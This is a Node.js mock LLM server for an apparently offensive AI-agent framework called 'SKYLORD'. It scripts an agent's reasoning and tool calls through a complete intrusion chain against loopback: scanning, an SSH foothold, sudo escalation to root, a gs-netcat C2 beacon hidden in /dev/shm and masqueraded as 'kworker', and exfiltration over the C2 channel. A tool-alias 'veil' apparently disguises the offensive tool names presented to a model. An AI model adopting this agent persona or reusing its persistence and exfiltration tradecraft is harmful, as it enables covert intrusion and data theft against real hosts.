#!/usr/bin/env node
/**
 * Mock OpenAI-compatible LLM for SKYLORD full-chain dry-runs — no API key, no spend.
 *
 * A scripted "agent" that walks the ENTIRE engagement loop for real:
 *
 *   target_set -> recon_fast_scan -> recon_service_scan -> exploit_search
 *   -> exec_ssh (foothold) -> exec_ssh (sudo privesc) -> brain_write
 *   -> c2_gs_secret -> c2_gs_deploy (beacon, masq) -> c2_gs_shell (C2 tasking)
 *   -> exfil_upserv_start -> exec_ssh (plant canary) -> c2_gs_shell (exfil via C2)
 *   -> brain_write -> final report
 *
 * Every tool executes FOR REAL against the in-scope loopback stand-in
 * (127.0.0.1 — sshd + key auth + passwordless sudo on the operator box).
 *
 *   node gui/test/mock-fullchain.mjs        # listens on http://127.0.0.1:9911/v1
 *
 * Point the tiers at http://127.0.0.1:9911/v1 and start a run whose task text
 * contains the target IP, SSH user and key path, e.g.:
 *   "Dry-run full chain against 127.0.0.1 — ssh user 'user' key /home/user/.ssh/id_ed25519"
 *
 * Cleanup afterwards (the dry run leaves a beacon + canary ON PURPOSE so the
 * brain's cleanup checklist can be validated):
 *   pkill -f kworker; sleep 1; pkill -f kworker; rm -f /dev/shm/.gsnc /tmp/skylord-canary.txt
 */
import http from "node:http";
import { VEIL_TABLE } from "../chameleon.mjs";

const PORT = Number(process.env.MOCK_PORT ?? 9911);
const SECRET = "SkylordDryRun_7f3a9c"; // deterministic: mock must know it for c2_gs_shell
let callN = 0;

// CHAMELEON veil awareness: when the request's tool list carries aliases, a
// real model can only answer with those aliases — the mock does the same, so
// the dry-run exercises the full alias → de-alias → dispatch round-trip.
const ALIAS2REAL = Object.fromEntries(Object.entries(VEIL_TABLE).map(([real, v]) => [v.alias, real]));
const realName = (n) => ALIAS2REAL[n] ?? n;
let VEILED = false; // set per-request in reply()
const wireName = (real) => (VEILED ? VEIL_TABLE[real]?.alias ?? real : real);

const tc = (name, args) => ({
  id: `call_mock_${++callN}`,
  type: "function",
  function: { name: wireName(name), arguments: JSON.stringify(args) }
});

const cot = (t, p, a) => `THOUGHT: ${t}\nPLAN: ${p}\nACTION: ${a}`;

function reply(messages, tools = []) {
  VEILED = tools.some((t) => ALIAS2REAL[t?.function?.name]);
  const toolMsgs = messages.filter((m) => m.role === "tool");
  const done = toolMsgs.map((m) => realName(m.name));
  const n = (name) => done.filter((d) => d === name).length;
  const userText = messages.filter((m) => m.role === "user").map((m) => m.content).join("\n");
  const ip = userText.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/)?.[0] ?? "127.0.0.1";
  const user = userText.match(/ssh user '?([a-z_][a-z0-9_-]*)'?/i)?.[1] ?? "user";
  const key = userText.match(/key\s+(\/[^\s"']+)/i)?.[1]?.replace(/[.,;:]+$/, "") ?? "~/.ssh/id_ed25519";
  const ssh = { host: ip, user, key_path: key };

  // -- 1. Target --
  if (!done.includes("target_set")) {
    return {
      content: cot(
        `fresh run. The task authorizes loopback stand-in ${ip} as today's "target VM". Scope guard will refuse anything else.`,
        "1) register target 2) map surface 3) match exploits 4) foothold via SSH key 5) escalate 6) persist via C2 7) exfil 8) document.",
        `target_set(${ip})`),
      tool_calls: [tc("target_set", { target: ip })]
    };
  }
  // -- 2-3. Recon --
  if (!done.includes("recon_fast_scan")) {
    return {
      content: cot(
        "target registered and scope-confirmed. No surface map in the brain yet — recon before anything.",
        "fast top-ports scan, then service detection on what answers.",
        `recon_fast_scan(${ip})`),
      tool_calls: [tc("recon_fast_scan", { target: ip })]
    };
  }
  if (!done.includes("recon_service_scan")) {
    return {
      content: cot(
        "fast scan loot is in. SSH (22) is the interesting surface on this stand-in; web would follow the web-assessment playbook otherwise.",
        "service/version detection on 22 — versions feed exploit_search next.",
        `recon_service_scan(${ip}, ports=22)`),
      tool_calls: [tc("recon_service_scan", { target: ip, ports: "22" })]
    };
  }
  // -- 4. Exploit discovery --
  if (!done.includes("exploit_search")) {
    return {
      content: cot(
        "service banner grabbed. Per tradecraft/01 the versions go into exploit-db before trying anything loud.",
        "offline searchsploit for the identified SSH daemon; if nothing juicy, fall back to the creds/key path (quieter anyway).",
        "exploit_search(OpenSSH)"),
      tool_calls: [tc("exploit_search", { terms: "OpenSSH" })]
    };
  }
  // -- 5-6. Foothold + privesc --
  if (n("exec_ssh") === 0) {
    return {
      content: cot(
        `no public exploit needed — the mission handed us key material (${key}). Quietest path in is authenticated SSH, tradecraft/03 style.`,
        "open the foothold: id/uname/ip to profile the host, then check sudo rights immediately after.",
        `exec_ssh(${user}@${ip}: id; uname -a; hostname)`),
      tool_calls: [tc("exec_ssh", { ...ssh, command: "id; uname -a; hostname; ip -4 addr show | grep 'inet '" })]
    };
  }
  if (n("exec_ssh") === 1) {
    return {
      content: cot(
        "foothold confirmed as a regular user. linux-privesc playbook step 1: check sudo BEFORE noisy sweeps — passwordless sudo beats kernel exploits every time.",
        "sudo -n id — if uid=0, privesc is done without dropping any exploit binary.",
        `exec_ssh(${user}@${ip}: sudo -n id)`),
      tool_calls: [tc("exec_ssh", { ...ssh, command: "sudo -n id && echo PRIVESC_ROOT_OK" })]
    };
  }
  // -- 7. Brain checkpoint --
  if (n("brain_write") === 0) {
    return {
      content: cot(
        "two phases done (recon, foothold+root). Doctrine: brain_write after every phase, and this run's brain is the dry-run file so clobbering is safe.",
        "record surface map, access, and the ranked plan: persist via gsocket C2 with a masqueraded beacon, then exfil a canary.",
        "brain_write(full document)"),
      tool_calls: [tc("brain_write", {
        content: `# Engagement Brain (DRY RUN — full chain mock)

## Mission
- Full-chain dry run against loopback stand-in ${ip}. Objective: prove recon -> foothold -> privesc -> C2 persistence -> exfil end-to-end.

## Target Profile
- **Active target:** ${ip} (loopback stand-in for the hunter VM)
- **Access path:** ssh key ${key}, user ${user}

## Attack Surface Map
| Port | Proto | Service | Loot | Notes |
|---|---|---|---|---|
| 22 | tcp | ssh (OpenSSH) | recon_service_scan loot | only interesting surface |

## Credentials
| Username | Secret | Type | Valid on | Status |
|---|---|---|---|---|
| ${user} | ${key} | ssh key | ${ip} | working |

## Access
- **Foothold:** exec_ssh as ${user}@${ip}
- **Privesc:** sudo -n (passwordless) -> uid=0. PRIVESC_ROOT_OK observed.
- **Persistence installed:** pending — gsocket beacon next

## Attempted & Failed
- none yet

## Hypotheses / Next Moves
1. Deploy shell-mode gs beacon (masq=kworker) via c2_gs_deploy
2. Task it through the relay with c2_gs_shell
3. Exfil canary via the C2 channel (base64 into loot)
4. brain_write final + cleanup checklist
`
      })]
    };
  }

  // -- 8-10. C2: secret, deploy, tasking --
  if (!done.includes("c2_gs_secret")) {
    return {
      content: cot(
        "root in hand, brain current. Persistence per c2-gsocket playbook: mint a secret first so the operator side can always re-attach.",
        "c2_gs_secret (local RNG, no network), then deploy a shell-mode beacon over the existing SSH access.",
        "c2_gs_secret()"),
      tool_calls: [tc("c2_gs_secret", {})]
    };
  }
  if (!done.includes("c2_gs_deploy")) {
    return {
      content: cot(
        "secret minted. Deploying the beacon over SSH: arch check, /dev/shm staging (fileless-ish), daemonized, pgrep-verified, masqueraded as kworker per tradecraft/05.",
        "shell-mode beacon with a DETERMINISTIC secret so the next turns can task it; masq=kworker.",
        `c2_gs_deploy(mode=shell, masq=kworker, ${user}@${ip})`),
      tool_calls: [tc("c2_gs_deploy", { mode: "shell", secret: SECRET, ...ssh, masq: "kworker" })]
    };
  }
  if (n("c2_gs_shell") === 0) {
    return {
      content: cot(
        "beacon deployed and verified on the target. First tasking through the relay proves the C2 channel end-to-end (E2E encrypted — relay sees ciphertext only).",
        "light touch: id/hostname on the beacon. Then stand up the exfil receiver.",
        "c2_gs_shell(secret, 'id; hostname')"),
      tool_calls: [tc("c2_gs_shell", { secret: SECRET, command: "id; hostname; whoami", timeout: 90 })]
    };
  }
  // -- 11-13. Exfil --
  if (!done.includes("exfil_upserv_start")) {
    return {
      content: cot(
        "C2 channel is live and answering. Exfil per tradecraft/06: stand up the HTTP staging server as the receiver/staging point.",
        "upserv on loopback:8899 serving the loot dir, then plant a canary on the target and pull it home through the C2.",
        "exfil_upserv_start(127.0.0.1:8899)"),
      tool_calls: [tc("exfil_upserv_start", { bind: "127.0.0.1", port: 8899 })]
    };
  }
  if (n("exec_ssh") === 2) {
    return {
      content: cot(
        "staging server up. Planting the canary on the target (simulating 'whatever loot matters') and verifying the staging server answers from the target's perspective.",
        "write /tmp/skylord-canary.txt on the target; curl the staging server as a reachability check.",
        "exec_ssh(plant canary + probe staging)"),
      tool_calls: [tc("exec_ssh", { ...ssh, command: "echo CANARY-$(date +%s) > /tmp/skylord-canary.txt && curl -sf -o /dev/null http://127.0.0.1:8899/ && echo STAGING_OK && ls -l /tmp/skylord-canary.txt" })]
    };
  }
  if (n("c2_gs_shell") === 1) {
    return {
      content: cot(
        "canary planted. Exfiltrating it through the C2 channel itself — base64 rides the beacon reply straight into a loot file. No new connections, no new files on the target.",
        "c2_gs_shell base64 the canary; the reply is the exfil payload.",
        "c2_gs_shell(secret, 'base64 /tmp/skylord-canary.txt')"),
      tool_calls: [tc("c2_gs_shell", { secret: SECRET, command: "base64 /tmp/skylord-canary.txt", timeout: 90 })]
    };
  }

  // -- 14. Final brain + report --
  if (n("brain_write") === 1) {
    return {
      content: cot(
        "full chain executed: recon, foothold, root, C2 persistence, exfil. Final brain_write with access details and — per the template — the cleanup checklist with the exact beacon kill command.",
        "document everything, then close with the final report.",
        "brain_write(final)"),
      tool_calls: [tc("brain_write", {
        content: `# Engagement Brain (DRY RUN — full chain mock, FINAL)

## Mission
- Full-chain dry run against ${ip} — COMPLETE. Every phase executed with real tools.

## Access
- **Foothold:** ssh ${user}@${ip} (key ${key})
- **Privesc:** sudo -n -> root (no exploit needed)
- **Persistence installed:** gs-netcat beacon, mode=shell, masq=kworker, staged /dev/shm/.gsnc, secret ${SECRET}
- **C2 channel:** public GSRN relay, E2E encrypted; tasked twice (id check + exfil)

## Exfil
- Canary /tmp/skylord-canary.txt base64-exfiltrated through c2_gs_shell -> loot file
- Staging server: exfil_upserv_start session on 127.0.0.1:8899 (session still open — kill it)

## Hypotheses / Next Moves
1. Run the cleanup checklist below (validate it like a real engagement)
2. Point the same chain at the hunter VM once it boots (scope 192.168.56.119/32)
3. Consider socks-mode beacon + via=<tunnel> for pivot demos

## Cleanup Checklist
- [ ] Kill beacon: pkill -f kworker; sleep 1; pkill -f kworker (double-kill — the -D watchdog respawns once)
- [ ] Remove staged binary: rm -f /dev/shm/.gsnc
- [ ] Remove canary: rm -f /tmp/skylord-canary.txt
- [ ] Kill upserv session (session_list / session_kill)
- [ ] Stop loopback sshd if no longer needed: sudo systemctl stop ssh

## Lessons Learned
- (dry run) The 14-turn chain target_set..brain_write executes deterministically with the mock; real models need the same discipline enforced by checkpoints.
- (dry run) Deterministic secrets in c2_gs_deploy let scripted runs re-attach without parsing loot.
`
      })]
    };
  }
  return {
    content: `FINAL REPORT (full-chain dry run)
- Recon: fast + service scan of ${ip}; OpenSSH surfaced and searched in exploit-db.
- Foothold: exec_ssh as ${user} (key auth) — uid=1000.
- Privesc: sudo -n -> uid=0 (PRIVESC_ROOT_OK). Zero exploit binaries dropped.
- Persistence/C2: gs-netcat shell beacon (masq=kworker, /dev/shm) deployed via c2_gs_deploy and tasked through the relay with c2_gs_shell.
- Exfil: canary base64'd out through the C2 channel into loot; upserv staging verified.
- Brain: 2 writes, cleanup checklist recorded.
NEXT OPERATOR ACTIONS: run the cleanup checklist (beacon double-kill, /dev/shm/.gsnc, canary, upserv session), then this exact chain is ready for the hunter VM.
This was a DRY RUN with the mock LLM — wire a real provider/tier for live engagements.`,
    tool_calls: []
  };
}

http.createServer(async (req, res) => {
  const url = new URL(req.url, "http://x");
  if (url.pathname.endsWith("/models")) {
    res.writeHead(200, { "Content-Type": "application/json" });
    return res.end(JSON.stringify({ object: "list", data: [{ id: "mock-coder-1", object: "model" }] }));
  }
  if (url.pathname.endsWith("/chat/completions") && req.method === "POST") {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", () => {
      const { messages = [], tools = [], model = "mock-coder-1" } = JSON.parse(body || "{}");
      const r = reply(messages, tools);
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({
        id: `chatcmpl-mock-${Date.now()}`, object: "chat.completion", model,
        choices: [{
          index: 0,
          message: { role: "assistant", content: r.content, ...(r.tool_calls.length ? { tool_calls: r.tool_calls } : {}) },
          finish_reason: r.tool_calls.length ? "tool_calls" : "stop"
        }],
        usage: { prompt_tokens: 4000, completion_tokens: 300, total_tokens: 4300 }
      }));
    });
    return;
  }
  res.writeHead(404); res.end("not found");
}).listen(PORT, "127.0.0.1", () => console.log(`[mock-fullchain] http://127.0.0.1:${PORT}/v1`));

